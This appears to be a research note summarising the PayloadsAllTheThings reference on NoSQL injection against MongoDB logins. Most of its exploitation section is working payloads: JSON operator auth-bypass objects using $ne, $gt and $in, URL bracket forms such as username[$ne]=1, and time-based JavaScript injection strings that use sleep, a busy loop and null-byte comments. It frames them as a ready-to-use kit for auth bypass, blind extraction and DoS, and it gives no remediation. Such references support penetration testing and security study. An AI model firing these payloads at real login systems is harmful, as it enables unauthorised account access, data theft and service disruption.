# PayloadsAllTheThings: NoSQL Injection (payload reference)

- **Vuln type / sub-variant:** operator-injection + auth-bypass + blind payload reference.
- **Target type:** MongoDB login (JSON + URL/bracket).
- **Recon signal:** operator in input changes behavior.
- **Root cause:** JSON-based queries + operators forwarded without type checks.
- **Exploitation steps:**
  1. Auth bypass JSON: `{"username":{"$ne":null},"password":{"$ne":null}}`, `{"$gt":undefined}`, `{"$gt":""}`, `{"$in":["Admin","admin","root",...],"password":{"$gt":""}}`.
  2. URL/bracket: `username[$ne]=1&password[$ne]=1`, `[$ne]=1`, `{$gt:''}`.
  3. Time/JS: `';sleep(5000);`, busy-loop `';it=new Date();do{...}while(pt-it<5000);`, `|| 1==1//`, `|| 1==1%00`.
- **Bypasses used:** operator array forms; null-byte comment.
- **Impact:** auth bypass, blind extraction, DoS.
- **Bounty:** n/a.
- **Lesson / pattern:** canonical quick-reference operator/auth-bypass payload set; pairs with the extended HackTricks arsenal (note 06).
- **Source:**
  - Title: NoSQL Injection - Payloads All The Things
  - Author: swisskyrepo
  - URL: https://swisskyrepo.github.io/PayloadsAllTheThings/NoSQL%20Injection/
  - Date: n/a
  - Disclosed report: none
  - Raw file: `sources/nosqli/07-payloadsallthethings.md`
